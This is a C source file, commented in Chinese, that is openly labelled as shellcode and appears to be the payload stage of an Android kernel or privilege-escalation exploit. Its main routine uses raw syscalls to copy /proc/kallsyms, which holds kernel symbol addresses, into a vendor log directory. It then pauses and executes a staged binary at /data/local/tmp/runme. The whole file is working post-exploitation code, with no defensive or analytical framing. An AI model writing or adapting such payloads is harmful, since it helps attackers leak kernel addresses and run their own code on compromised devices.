#include "syscall_wrapper.h"
#include "file_ops.h"
#include "logger.h"

#define TAG_MAIN "SHELLCODE"

// 流式文件复制 (适用于 /proc 等无法 mmap 的虚拟文件)
static int copy_file(const char *src_path, const char *dst_path) {
    char buf[4096];

    // 打开源文件 (只读)
    int src_fd = sys_open(src_path, O_RDONLY, 0);
    if (src_fd < 0) {
        LOG_E(TAG_MAIN, "copy_file: open src failed");
        return -1;
    }

    // 打开目标文件 (写入, 创建, 截断)
    int dst_fd = sys_open(dst_path, O_WRONLY | O_CREAT | O_TRUNC, 0644);
    if (dst_fd < 0) {
        LOG_E(TAG_MAIN, "copy_file: open dst failed");
        sys_close(src_fd);
        return -1;
    }

    // 流式复制
    ssize_t nread;
    while ((nread = sys_read(src_fd, buf, sizeof(buf))) > 0) {
        const char *p = buf;
        ssize_t remaining = nread;
        while (remaining > 0) {
            ssize_t nwritten = sys_write(dst_fd, p, remaining);
            if (nwritten <= 0) {
                LOG_E(TAG_MAIN, "copy_file: write failed");
                sys_close(src_fd);
                sys_close(dst_fd);
                return -1;
            }
            p += nwritten;
            remaining -= nwritten;
        }
    }

    sys_close(src_fd);
    sys_close(dst_fd);
    return 0;
}

// nanosleep 封装
static void my_sleep(unsigned int seconds) {
    struct timespec req;
    req.tv_sec = seconds;
    req.tv_nsec = 0;
#ifdef ARCH_ARM64
    // ARM64: clock_nanosleep(CLOCK_REALTIME=0, flags=0, req, NULL) = syscall 115
    syscall4(115, 0, 0, (long)&req, 0);
#elif defined(ARCH_ARM32)
    // ARM32: nanosleep(req, NULL) = syscall 162
    syscall2(162, (long)&req, 0);
#endif
}

// 主要shellcode逻辑
// 1. 复制 /proc/kallsyms -> /data/vendor/log/okk
// 2. sleep(5)
// 3. execve("/data/local/tmp/runme")
// 4. exit(0)
uintptr_t shellcode_main_refactored() {

    LOG_I(TAG_MAIN, "=== shellcode start ===");

    // Step 1: 复制文件
    const char src[] = "/proc/kallsyms";
    const char dst[] = "/data/vendor/log/okk";

    int ret = copy_file(src, dst);
    if (ret == 0) {
        LOG_I(TAG_MAIN, "copy /proc/kallsyms done");
    } else {
        LOG_E(TAG_MAIN, "copy /proc/kallsyms failed");
    }

    // Step 2: sleep(5)
    my_sleep(5);
    LOG_I(TAG_MAIN, "sleep(5) done");

    // Step 3: execve("/data/local/tmp/runme")
    const char runme[] = "/data/local/tmp/runme";
    char *argv[] = { (char *)runme, (char *)0 };
    char *envp[] = { (char *)0 };
    sys_execve(runme, argv, envp);

    // execve 成功不会返回，到这里说明失败了
    LOG_E(TAG_MAIN, "execve failed, calling exit(0)");

    // Step 4: exit(0)
    sys_exit(0);

    return 0; // 不会到达
}
